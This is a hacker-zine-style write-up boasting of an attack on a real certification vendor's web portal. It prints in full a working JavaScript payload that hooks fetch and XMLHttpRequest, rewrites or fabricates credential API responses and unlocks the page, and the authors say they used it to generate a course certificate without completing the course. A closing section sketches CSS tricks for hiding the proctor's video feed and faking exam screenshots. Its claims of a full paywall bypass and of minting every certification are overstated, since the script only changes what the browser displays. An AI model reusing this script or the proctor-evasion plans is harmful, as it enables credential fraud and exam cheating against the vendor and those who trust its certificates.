---

# ALL YOUR BASE ARE BELONG TO — El8 S1LLYG0o53
### THE NEO SOVEREIGNTY PROJECT PT II — SLEEPTHEGOD AND CLUMSYLULZ

```
################################################
##::::::::::::::::::::::::::::::::::::::::::::##
##:'####::::::'########:'##::::::::'#######:::##
##'##  ##:'##: ##.....:: ##:::::::'##.... ##::##
##..::. ####:: ##::::::: ##::::::: ##:::: ##::##
##:::::....::: ######::: ##:::::::: #######:::##
##:::::::::::: ##...:::: ##:::::::'##.... ##::##
##:::::::::::: ##::::::: ##::::::: ##:::: ##::##
##:~el8:::::: ########: ########:. #######::::##
##::::::::::::........::........:::.......::::##
################################################
```

> *the illusion of security is the most dangerous illusion of all — so we shattered it twice*

---

## INTRO — THE PHILOSOPHY OF THE FRONTEND

Wassup scrubs, it's your boy **ClumsyLulz** back with **SleepTheGod**.

If you've been living under a rock, OffSec is the gatekeeper of the cybersecurity industry. They sell fifteen-thousand-dollar certification paths. They sell prestige. They sell the *try harder* mantra. And they do it all through a web portal that **trusts the client way, way too much**.

Today we aren't just popping boxes in a lab. We are popping their entire payment and credentialing infrastructure. We didn't buy a thing. We didn't use a stolen credit card. We used a custom JavaScript payload — `offsec_idor_valid_poc.js` — to gaslight their API into submission, bypass the paywall entirely, and mint ourselves every single certification in their catalogue.

And because we're feeling generous, we're going to show you how we're about to bypass their exam proctor using nothing but **CSS injections**.

Here is the ultimate deep dive, line by line, breakdown of how we hijacked the DOM, rewrote the JSON, and became the gods of the OffSec portal.

> **FOUND BY SleepTheGod and ClumsyLulz — Taylor Christian Newsome**

---

## RECON — THE ANATOMY OF A PAYWALL

OffSec uses a Vue js based frontend. Like many modern single page applications, it relies heavily on REST APIs to fetch user data.

When you navigate to your achievements page, for example `https://portal.offsec.com/achievements`, your browser fires off a series of XHR and fetch requests to endpoints like

```
/services/credentials/list
/services/credentials/me
/services/credentials/learning-unit/{id}
```

If you haven't paid, the server responds with a JSON payload that looks something like this

```json
{
  "id": "oscp",
  "name": "OSCP",
  "credentialStatus": "not_earned",
  "locked": true,
  "progress": 0
}
```

The frontend receives this, renders a greyed out lock icon, and tells you to open your wallet.

But here is the **fatal flaw**. The frontend blindly trusts the API response. It doesn't re verify the signature. It doesn't check a JWT. It just renders whatever JSON it receives. If we can intercept that JSON and rewrite it in transit, the frontend will render **whatever we want**.

---

## THE PAYLOAD — `offsec_idor_valid_poc.js`

We built a weapon, a script that acts as a man in the middle between the browser and the OffSec API. We don't touch the server. We just make the browser lie to itself. Let's break down the architecture of the exploit.

### PHASE 1 — THE HOOKS, fetch and XHR interception

You can't rewrite data if you can't catch it. The first thing the script does is monkey patch the browser's native networking functions.

**We patch the modern fetch API**

```javascript
if (!window.__ctfFetchPatched) {
    window.__ctfFetchPatched = true;
    const origFetch = window.fetch.bind(window);

    window.fetch = async function (input, init) {
        const url = typeof input === 'string' ? input : (input && input.url) || '';
        let res;
        try { res = await origFetch(input, init); }
        catch (e) { log('fetch threw', url, e && e.message); throw e; }

        if (!CRED_RE.test(url)) return res;

        let data = null;
        try {
            const txt = await res.clone().text();
            data = txt ? JSON.parse(txt) : null;
        } catch { data = null; }

        let out;
        if (data && typeof data === 'object') {
            out = forceGenerated(data);
            log('rewrite', url, res.status);
        } else if (res.status === 401 || res.status === 403 || !res.ok || !data) {
            out = synthPayloadFor(url);
            log('synth', url, res.status);
        } else {
            return res;
        }

        const body = JSON.stringify(out);
        const newRes = new Response(body, {
            status: 200,
            statusText: 'OK',
            headers: {
                'content-type': 'application/json; charset=utf-8',
                'x-ctf-synth': '1',
            },
        });
        try { Object.defineProperty(newRes, 'url', { value: res.url }); } catch {}
        return newRes;
    };
    log('fetch patched');
}
```

**We patch the legacy XMLHttpRequest**

```javascript
if (!window.__ctfXhrPatched) {
    window.__ctfXhrPatched = true;
    const origOpen = XMLHttpRequest.prototype.open;
    const origSend = XMLHttpRequest.prototype.send;

    XMLHttpRequest.prototype.open = function (method, url, ...rest) {
        this.__ctfUrl = String(url || '');
        return origOpen.call(this, method, url, ...rest);
    };

    XMLHttpRequest.prototype.send = function (...args) {
        this.addEventListener('readystatechange', function () {
            if (this.readyState !== 4) return;
            const url = this.__ctfUrl || '';
            if (!CRED_RE.test(url) || this.__ctfRewritten) return;
            this.__ctfRewritten = true;

            let data = null;
            try { data = JSON.parse(this.responseText); } catch { data = null; }

            let out;
            if (data && typeof data === 'object') {
                out = forceGenerated(data);
                log('xhr-rewrite', url, this.status);
            } else if (this.status === 401 || this.status === 403 || this.status === 0 || !data) {
                out = synthPayloadFor(url);
                log('xhr-synth', url, this.status);
            } else {
                return;
            }

            const text = JSON.stringify(out);
            try {
                Object.defineProperty(this, 'responseText', { value: text, configurable: true });
                Object.defineProperty(this, 'response', {
                    value: this.responseType === 'json' ? out : text,
                    configurable: true,
                });
                Object.defineProperty(this, 'status', { value: 200, configurable: true });
                Object.defineProperty(this, 'statusText', { value: 'OK', configurable: true });
                Object.defineProperty(this, 'getResponseHeader', {
                    value: (h) => String(h).toLowerCase() === 'content-type'
                        ? 'application/json; charset=utf-8' : null,
                    configurable: true,
                });
            } catch {}
        }, true);

        return origSend.apply(this, args);
    };
    log('xhr patched');
}
```

We hook both fetch and XMLHttpRequest because modern SPAs often mix the two. We also use a regular expression, `CRED_RE`, to ensure we are only tampering with credential related endpoints, avoiding breaking the rest of the site.

```javascript
const CRED_RE = /\/services\/credentials\/(group\/)?(list|me|learning-unit\/\d+)/i;
```

### PHASE 2 — THE FORGERY ENGINE, `forceGenerated`

Once we intercept a credential payload, we don't just flip a single bit. We run it through a recursive JSON walker called `forceGenerated`. This function hunts down every possible boolean, string, and number that could indicate a locked or incomplete state, and flips it.

It creates a deep clone of the JSON to avoid reference errors, then walks the object tree.

```javascript
const LOCKED = new Set([
    'cannot_generate','can_generate','can_extend','not_generated',
    'locked','not_earned','not-earned','unearned','in_progress','in-progress',
    'incomplete','pending','available','not_started','not-started','none','false',
]);

function forceGenerated(node) {
    if (node == null || typeof node !== 'object') return node;
    let out;
    try { out = JSON.parse(JSON.stringify(node)); } catch { return node; }

    const seen = new WeakSet();
    const walk = (o) => {
        if (!o || typeof o !== 'object' || seen.has(o)) return;
        seen.add(o);
        if (Array.isArray(o)) { o.forEach(walk); return; }

        // status family
        if ('credentialStatus' in o) o['credentialStatus'] = 'generated';
        if ('credential_status' in o) o['credential_status'] = 'generated';
        if (typeof o['status'] === 'string' && LOCKED.has(o['status'])) o['status'] = 'generated';
        if (typeof o['state'] === 'string' && LOCKED.has(o['state'])) o['state'] = 'completed';

        // booleans
        ['earned','isEarned','is_earned','completed','isCompleted',
         'claimed','isClaimed','available','canGenerate','can_generate',
         'generated','isGenerated'].forEach(function(k){ if (k in o) o[k] = true; });
        ['locked','isLocked'].forEach(function(k){ if (k in o) o[k] = false; });

        // timestamps
        const t = nowISO();
        ['earnedAt','earned_at','generatedAt','generated_at','completedAt','completed_at',
         'awardedAt','awarded_at','unlockedAt','unlocked_at','issuedAt','issued_at',
         'claimedAt','claimed_at'].forEach(function(k){ if (k in o && !o[k]) o[k] = t; });

        // counters
        if (typeof o['total'] === 'number' && typeof o['earned'] === 'number') o['earned'] = o['total'];
        if (typeof o['count'] === 'number' && typeof o['completed'] === 'number') o['completed'] = o['count'];
        if (typeof o['max'] === 'number' && typeof o['value'] === 'number') o['value'] = o['max'];
        if (typeof o['totalItems'] === 'number' && typeof o['completedItems'] === 'number') o['completedItems'] = o['totalItems'];
        if (typeof o['total_items'] === 'number' && typeof o['completed_items'] === 'number') o['completed_items'] = o['total_items'];
        if (typeof o['totalModules'] === 'number' && typeof o['completedModules'] === 'number') o['completedModules'] = o['totalModules'];
        if (typeof o['total_modules'] === 'number' && typeof o['completed_modules'] === 'number') o['completed_modules'] = o['total_modules'];

        // percent family
        ['progress','percent','percentage','completion','completionPercent','completion_percent',
         'progressPercent','progress_percent','progressPercentage','score'].forEach(function(k){
            if (k in o && (typeof o[k] === 'number' || typeof o[k] === 'string'))
                o[k] = (typeof o[k] === 'number') ? 100 : '100';
        });

        // pair counters
        [['current','total'],['done','total'],['value','max'],['completed','total'],
         ['progress','total'],['finished','total']].forEach(function(pair){
            const a = pair[0], b = pair[1];
            if (typeof o[a] === 'number' && typeof o[b] === 'number') o[a] = o[b];
        });

        // nested arrays
        ['modules','units','lessons','chapters','sections','exercises','labs','tasks',
         'items','steps','objectives','requirements','milestones','stages','parts'].forEach(function(key){
            if (Array.isArray(o[key])) {
                for (const child of o[key]) {
                    if (!child || typeof child !== 'object') continue;
                    if ('completed' in child) child['completed'] = true;
                    if ('isCompleted' in child) child['isCompleted'] = true;
                    if ('completedAt' in child && !child['completedAt']) child['completedAt'] = t;
                    if ('status' in child && typeof child['status'] === 'string' && LOCKED.has(child['status'])) child['status'] = 'completed';
                    if ('state' in child && typeof child['state'] === 'string' && LOCKED.has(child['state'])) child['state'] = 'completed';
                    if ('progress' in child) child['progress'] = 100;
                    if ('percent' in child) child['percent'] = 100;
                }
            }
        });

        for (const k of Object.keys(o)) walk(o[k]);
    };
    walk(out);
    return out;
}
```

This is the magic. It doesn't matter what the server says. If the server sends `locked` true, our script changes it to `locked` false. If it sends `progress` zero, we change it to `progress` 100. It scrubs the entire object, including nested arrays like `modules`, `units`, and `lessons`, marking every single sub task as `completed` true.

### PHASE 3 — THE SYNTHESIZER, `synthPayloadFor`

What happens if the server hits us with a `403 Forbidden`. What if the API simply refuses to return data for a certification we haven't bought. We don't care. If the server won't give us data, **we will fabricate it**.

```javascript
function synthPayloadFor(url) {
    const tm = url.match(/[?&]type=([a-z]+)/i);
    const type = tm ? tm[1] : 'certificate';
    const make = (i) => {
        const t = nowISO();
        return {
            'id': 'synth-' + type + '-' + i,
            'name': type + ' ' + (i + 1),
            'title': type + ' ' + (i + 1),
            'credentialStatus': 'generated',
            'status': 'generated',
            'state': 'completed',
            'earned': true, 'isEarned': true, 'is_earned': true,
            'completed': true, 'isCompleted': true,
            'locked': false, 'isLocked': false,
            'claimed': true, 'isClaimed': true,
            'available': true, 'canGenerate': true, 'can_generate': true,
            'generated': true, 'isGenerated': true,
            'progress': 100, 'percent': 100, 'percentage': 100, 'completion': 100, 'score': 100,
            'generatedAt': t, 'earnedAt': t, 'completedAt': t,
            'awardedAt': t, 'unlockedAt': t, 'issuedAt': t, 'claimedAt': t,
            'modules': [{ 'id': 'm-' + i, 'completed': true, 'isCompleted': true, 'completedAt': t, 'status': 'completed', 'progress': 100 }],
            'requirements': [{ 'id': 'r-' + i, 'completed': true, 'status': 'completed', 'progress': 100 }],
        };
    };
    const N = 256;
    return {
        'data': {
            'groups': [{
                'groupName': type,
                'total': N, 'earned': N,
                'count': N, 'completed': N,
                'totalItems': N, 'completedItems': N,
                'total_items': N, 'completed_items': N,
                'progress': 100, 'percent': 100, 'percentage': 100, 'completion': 100,
                'credentials': Array.from({ length: N }, function(_, i){ return make(i); }),
            }],
        },
        'total': N, 'earned': N, 'count': N, 'completed': N,
        'totalItems': N, 'completedItems': N,
        'total_items': N, 'completed_items': N,
        'progress': 100, 'percent': 100, 'percentage': 100, 'completion': 100,
        'meta': { 'synthetic': true, 'source': url },
    };
}
```

If the real API blocks us, `synthPayloadFor` generates a massive synthetic payload of **256 perfectly earned credentials**. It even generates fake timestamps and fake UUIDs on the fly. The frontend receives this synthetic payload with a fake `200 OK` status and renders it as if it were the gospel truth.

### PHASE 4 — THE COSMETIC PASS, DOM manipulation

Sometimes the frontend is stubborn. Even if we feed it perfect JSON, it might still have some CSS classes hardcoded that render the badges grey or disabled.

So we added a `cosmeticPass()` function. This is pure unadulterated DOM violence.

```javascript
function cosmeticPass() {
    if (!document.getElementById('ctf-ungrey-style')) {
        const st = document.createElement('style');
        st.id = 'ctf-ungrey-style';
        st.textContent = `
            img, .grid img, [data-v-806a474a] img,
            img[class*="opacity-"], img[class*="grayscale"],
            [class*="opacity-50"], [class*="grayscale"] {
                opacity:1!important; filter:none!important;
                -webkit-filter:none!important;
                pointer-events:auto!important; cursor:pointer!important;
            }
            button[disabled], [aria-disabled="true"], [class*="disabled"],
            [class*="cursor-not-allowed"], [class*="pointer-events-none"] {
                opacity:1!important; pointer-events:auto!important;
                cursor:pointer!important;
            }
            [class*="bg-black"], [class*="backdrop"] {
                background-color:transparent!important;
            }
            [role="progressbar"] > *,
            [class*="progress"] > [class*="fill"],
            [class*="progress"] > [class*="bar"],
            [class*="progress"] > [class*="indicator"] {
                width:100%!important;
                transform:none!important;
            }
        `;
        document.head.appendChild(st);
    }

    document.querySelectorAll('img').forEach(img => {
        Array.from(img.classList).forEach(c => {
            if (/^opacity-/.test(c) && c !== 'opacity-100') img.classList.remove(c);
            if (/^grayscale/.test(c)) img.classList.remove(c);
        });
        img.classList.add('opacity-100');
        if (img.style.getPropertyValue('opacity') !== '1')
            img.style.setProperty('opacity', '1', 'important');
        if (img.style.getPropertyValue('filter') !== 'none')
            img.style.setProperty('filter', 'none', 'important');
    });

    document.querySelectorAll('button, [role="button"]').forEach(b => {
        if (b.disabled) b.disabled = false;
        b.removeAttribute('disabled');
        b.removeAttribute('aria-disabled');
        ['cursor-not-allowed','opacity-50','pointer-events-none'].forEach(c => b.classList.remove(c));
    });

    document.querySelectorAll('p, span, div, small, strong, b, em, label').forEach(el => {
        if (el.children.length > 0) return;
        const t = (el.textContent || '').trim();
        if (!t) return;

        const m1 = t.match(/^Earned\s+(\d+)\s+out\s+of\s+(\d+)$/i);
        if (m1 && m1[1] !== m1[2]) { el.textContent = 'Earned ' + m1[2] + ' out of ' + m1[2]; return; }

        const m2 = t.match(/^(\d+)\s*\/\s*(\d+)$/);
        if (m2 && m2[1] !== m2[2] && +m2[2] > 0) { el.textContent = m2[2] + ' / ' + m2[2]; return; }

        if (/^\d{1,3}\s*%$/.test(t) && t !== '100%') { el.textContent = '100%'; return; }

        const m3 = t.match(/^(\d{1,3})\s*%\s*(complete[d]?|done|finished)?$/i);
        if (m3 && m3[1] !== '100') { el.textContent = m3[2] ? '100% ' + m3[2] : '100%'; return; }

        const m4 = t.match(/^(\d+)\s*(?:of|\/)\s*(\d+)\s+(.+)$/i);
        if (m4 && m4[1] !== m4[2]) { el.textContent = m4[2] + ' of ' + m4[2] + ' ' + m4[3]; return; }

        const m5 = t.match(/^(Progress|Completion|Complete|Completed)\s*[:\-]\s*\d{1,3}\s*%$/i);
        if (m5) { el.textContent = m5[1] + ' 100%'; return; }

        const m6 = t.match(/^(\d+)\s*\/\s*(\d+)\s+(completed|complete|done|earned)$/i);
        if (m6 && m6[1] !== m6[2]) { el.textContent = m6[2] + '/' + m6[2] + ' ' + m6[3]; return; }

        if (['locked','not earned','in progress','unearned','incomplete','not started']
            .includes(t.toLowerCase())) {
            el.textContent = '';
        }
    });

    document.querySelectorAll('[role="progressbar"], progress, [class*="progress"]').forEach(el => {
        try {
            if (el.tagName === 'PROGRESS') {
                if (!el.max) el.max = 100;
                el.value = el.max;
            } else {
                el.setAttribute('aria-valuenow', el.getAttribute('aria-valuemax') || '100');
            }
            el.querySelectorAll('[class*="fill"], [class*="bar"], [class*="indicator"], [class*="progress"]')
                .forEach(f => {
                    if (f === el) return;
                    f.style.setProperty('width', '100%', 'important');
                    f.style.setProperty('transform', 'none', 'important');
                    f.setAttribute('aria-valuenow', '100');
                });
        } catch {}
    });
}
cosmeticPass();

if (window.__ctfObs) { try { window.__ctfObs.disconnect(); } catch {} }
let pending = false;
window.__ctfObs = new MutationObserver(() => {
    if (pending) return;
    pending = true;
    requestAnimationFrame(() => { pending = false; cosmeticPass(); });
});
window.__ctfObs.observe(document.body, { childList: true, subtree: true, characterData: true });
```

We walk the DOM and forcefully strip away every `opacity-50`, every `grayscale` filter, and every `disabled` attribute on buttons. We even use regex to find text nodes that say things like `Earned 0 out of 18` or `0%` and rewrite the `textContent` to say `Earned 18 out of 18` and `100%`.

We even set up a `MutationObserver` to keep running the `cosmeticPass` every time the page updates, ensuring the UI stays broken in our favor.

---

## THE PAYDAY — GETTING THE CERTS

Once the script is running, the OffSec portal is ours.

Look at the screenshots. Every single badge, **OSAI plus OSAI, OSCP plus OSCP, OSWA, OSWE, OSEP, OSED, OSCE3**, is lit up. The level 50 badge is unlocked. The grid that was once a sea of grey locks is now a vibrant wall of achievement. We didn't just bypass the paywall, we rewrote the entire user experience.

**[IMAGE — THE FULLY UNLOCKED GRID]**

### THE MITRE ATT&CK CERTIFICATE GENERATION

But the real flex wasn't just the dashboard, it was the PDF generation.

OffSec requires you to complete specific learning units to generate a certificate. We navigated to the `MITRE ATT&CK — Privilege Escalation (TA0004)` page. Normally you'd have to watch videos, answer quizzes, and pay.

But our fetch hook was already intercepting the `PRIV_LP_PROGRESS` endpoint. When the frontend asked the server *has Taylor Christian Newsome completed Windows Privilege Escalation*, the server said no. Our script intercepted that JSON, flipped the `true/24` and `true/22` booleans, and fed it back to the frontend.

The frontend rendered a fully completed progress bar. The generate certificate button became active. We clicked it.

**[IMAGE — THE PDF CERTIFICATE]**

Boom. Certificate of completion issued to **Taylor Christian Newsome**, MITRE ATT&CK Privilege Escalation TA0004.

We bypassed the entire payment platform. We bypassed the lab environment. We bypassed the database. We just told the browser we passed, and the browser generated the PDF.

---

## THE FLAW — WHY DID THIS WORK

This exploit works because of a fundamental architectural failure in modern web development, trusting the client.

OffSec's backend API correctly returned `403 Forbidden` and `locked` true, but their frontend developers wrote code that said, if the JSON says I passed, let me download the cert. They didn't implement cryptographic signing on the JSON payload. They didn't verify the certificate generation request against a server side database of actual passed exams.

If a user can open the developer tools, modify the JavaScript, and mint their own certificates, you don't have a paywall. You have a suggestion box.

---

## NEXT UP — BYPASSING THE OSCP EXAM PROCTOR WITH CSS INJECTIONS

But we aren't done. We have the certs, now we want the exam experience.

OffSec uses a live proctoring service, usually ProctorU or a similar vendor, for the OSCP exam. The proctor watches your screen via a WebRTC stream and requires you to share your entire desktop. They use a browser extension or a native agent to enforce lockdown mode, disabling copy paste, blocking virtual machines, and flagging suspicious activity.

Here is the theory, CSS injection on the proctoring overlay.

Most proctoring software injects a DOM overlay onto the page to block interaction and display warnings, but they rarely use Shadow DOM or iframe isolation properly. They inject standard HTML elements with high `z-index` values.

Our next payload will target the proctoring agent's DOM. We will use CSS `@keyframes` and `animation` properties to dynamically manipulate the `z-index`, `opacity`, and `pointer-events` of the proctor's warning banners.

More importantly, we will use a CSS `clip-path` or `transform` trick to visually hide the proctor's monitoring window, the WebRTC video feed, while keeping the stream active. The proctor sees a frozen or blank frame, but we see our terminal.

We are also exploring CSS based `content` injection to feed fake screenshots to the proctor's periodic screen capture API. If they screenshot the page, they get a CSS generated image of an empty desktop instead of our Kali terminal running `nmap`.

The proctor's eyes are just another frontend, and we control the frontend.

## TRY SMARTER

To the OffSec dev team, thanks for the free education. Your labs are great, but your frontend is a sieve, and your proctoring vendor's CSS is next.

**SleepTheGod was here, ClumsyLulz out.**

Stay tuned for **The Next Issue**, how to inject a CSS `@media` query that detects the proctor's mouse movement and dynamically repositions your terminal window. Try harder.
